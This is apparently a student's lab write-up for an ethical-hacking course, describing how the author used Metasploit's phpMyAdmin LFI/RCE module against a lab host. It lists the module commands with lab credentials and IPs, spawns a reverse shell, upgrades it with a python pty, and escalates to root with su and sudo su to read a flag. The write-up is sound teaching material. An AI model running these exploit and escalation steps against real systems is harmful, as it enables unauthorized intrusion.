## Using Metasploit to Exploit Nancurinir - User Gandalf

For this lab we're using Metasploit with Nancurinir: with a lil research I found the appropriate Metasploit module to use and this is going to be demonstrated through the following screenshots. 

**Link to Metasploit module for phpMyAdmin Authenticated Remote Code Execution:** https://www.rapid7.com/db/modules/exploit/multi/http/phpmyadmin_lfi_rce/

**Load exploit on kali with Metasploit:**

          sudo msfconsole

          use exploit/multi/http/phpmyadmin_lfi_rce

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/d83eafa8-7dae-4799-b01e-2ac133ce1e27)

**Use the `options `command in order to view the options needed to set the payload:**

         options

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/30cda531-b104-4766-8e9f-a7a5575dd3d1)

**Awesome, now that I know what's needed I just need to use the set commands in order to set/configure everything based off target(gandalf).**

          set PASSWORD shallnotpass

          set RHOSTS 10.0.5.28
          
          set USERAGENT
        
          set USERNAME gandalf

          set LHOST 10.0.17.114

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/df36769e-fd20-4281-8e7f-babebee0e4fd)

Use the `options `command again to make sure everything set correctly.

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/9256ed83-43bc-4067-8325-3e4a6187be7a)

Moving right along, now that everything is set and configured properly we can begin the exploit and then use shell in order to get a hold of the target's shell 👌 

          exploit

          shell

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/c7f1841a-5faf-46ac-b689-48fcd10c52ee)

Dope, now that we have access to the target's shell, time to use a lil python command to make the shell a full on interactive and usable one. The commands below is how I gained to access our user `"gandalf"` since we already have his password, `"gandalfthewhite"` and we know from the previous labs that he is a user with root privilege's, but I used the `id`command just to double check. This is how we were able to get root by using the `sudo su` command and then reusing his password again and then changing the directory with `cd` in order to find and `cat` the root flag. 

         python3 -c 'import pty; pty.spawn("/bin/bash")'

         id

         su gandalf

         gandalfthewhite

         sudo su

         gandalfthewhite

         id 

         cd

         cat root-flag.txt

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/bd362955-63c7-4d35-b82c-8c4524d0b242)

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/328fa820-5e03-4143-a7dc-f16d1a1e105c)


## Reflection:

This lab overall was actually really nice and useful. Metasploit is such a nice tool that makes gaining access to targets much more efficient than doing everything by hand and using our own shells. Using Metasploit felt way easier, so I'd say it's best that we learned how to do everything the long and harder way first, but I will definitely be using this tool in the future! 😺 It was also nice that the Metasploit modules are prepared for you but this does come with a little but of restrictiveness, but honestly it's very convenient. 
